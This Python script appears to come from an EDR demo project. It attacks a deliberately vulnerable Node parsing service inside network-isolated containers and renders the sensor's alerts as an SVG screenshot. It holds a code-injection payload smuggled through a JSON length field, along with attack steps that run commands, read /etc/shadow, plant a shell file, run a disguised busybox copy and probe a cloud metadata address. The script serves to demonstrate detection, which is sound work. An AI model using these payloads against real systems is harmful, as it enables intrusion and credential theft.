#!/usr/bin/env python3
"""Attack a vulnerable service (CVE-2026-134814) under mini-edr and save what the terminal shows as docs/alerts.svg.

Needs the images binary-parser-lab:vuln (built by test/e2e.py) and mini-edr. The attacks are harmless and there is no network.
"""
import html, json, re, subprocess, time
from pathlib import Path

DOCS = Path(__file__).resolve().parent
SENSOR, TARGET = "edr-screen-sensor", "edr-screen-target"
STEPS = [  # JavaScript that the vulnerability runs inside the service
    "r('child_process').execSync('id')",
    "fs.readFileSync('/etc/shadow')",
    "fs.writeFileSync('/app/shell.js', '')",
    "fs.copyFileSync('/bin/busybox', '/srv/update'); r('child_process').execFileSync('/srv/update', ['true'])",
    "r('net').connect(80, '64:ff9b::a9fe:a9fe').on('error', () => {})",
]
SEND = """(async () => { for (let i = 0; i < 50; i++) { try {
  await fetch('http://127.0.0.1:3000/parse', {method: 'POST', body: JSON.stringify({lengthField: process.env.W, dataB64: 'AQc='})}); break; }
  catch { await new Promise((r) => setTimeout(r, 100)); } } })()"""
COLORS = {"90": "#8b949e", "1;31": "#ff7b72", "33": "#e3b341", "36": "#76e3ea", "1": "#f0f6fc"}


def docker(*a, **kw):
    return subprocess.run(["docker", *a], check=True, stdout=subprocess.PIPE, text=True, encoding="utf-8", **kw).stdout


def record():
    try:
        docker("run", "-d", "--name", SENSOR, "--network", "none", "--pid", "host", "--cap-drop", "ALL", "--cap-add", "BPF",
               "--cap-add", "PERFMON", "mini-edr", "-alerts-only")
        while '"ready"' not in docker("logs", SENSOR):
            time.sleep(0.1)
        docker("run", "-d", "--name", TARGET, "--network", "none", "binary-parser-lab:vuln")
        for code in STEPS:
            js = "const r = process.mainModule.require, fs = r('fs'); " + code
            docker("exec", "-e", f"W=len+(new Function('process', {json.dumps(js)})(process),0)", TARGET, "node", "-e", SEND)
            time.sleep(1)
        cid = docker("inspect", "-f", "{{.Id}}", TARGET)[:12]
        docker("stop", SENSOR)
        return "".join(l + "\n" for l in docker("logs", SENSOR).splitlines() if cid in l)  # other containers may be running here
    finally:
        subprocess.run(["docker", "rm", "-f", SENSOR, TARGET], capture_output=True)


def svg(text):
    lines = ["\x1b[90m$\x1b[0m docker compose run --rm mini-edr -alerts-only | jq -rf docs/alerts.jq", ""] + text.rstrip().splitlines()
    width = max(len(re.sub(r"\x1b\[[\d;]*m", "", l)) for l in lines) * 8.4 + 40
    out = []
    for n, line in enumerate(lines):
        color, x = "#c9d1d9", 20.0
        for part in re.split(r"(\x1b\[[\d;]*m)", line):
            if part.startswith("\x1b"):
                color = COLORS.get(part[2:-1], "#c9d1d9")
            elif part:
                word = part.strip()  # browsers drop the spaces at both ends
                left = x + (len(part) - len(part.lstrip())) * 8.4
                if word:
                    out.append(f'<text x="{left:.1f}" y="{62 + n * 19}" fill="{color}" textLength="{len(word) * 8.4:.1f}">{html.escape(word)}</text>')
                x += len(part) * 8.4
    height = 62 + len(lines) * 19 + 4
    dots = "".join(f'<circle cx="{22 + i * 20}" cy="20" r="6" fill="{c}"/>' for i, c in enumerate(("#ff5f56", "#ffbd2e", "#27c93f")))
    return (f'<svg xmlns="http://www.w3.org/2000/svg" width="{width:.0f}" height="{height}" viewBox="0 0 {width:.0f} {height}" '
            f'font-family="ui-monospace,SFMono-Regular,Menlo,Consolas,monospace" font-size="14">'
            f'<rect width="100%" height="100%" rx="10" fill="#0d1117"/>{dots}{"".join(out)}</svg>\n')


log = record()
text = docker("run", "--rm", "-i", "-v", f"{DOCS}:/docs:ro", "ghcr.io/jqlang/jq:1.8.1", "-rf", "/docs/alerts.jq", input=log)
(DOCS / "alerts.svg").write_text(svg(text), "utf-8", newline="\n")
print(log + text)
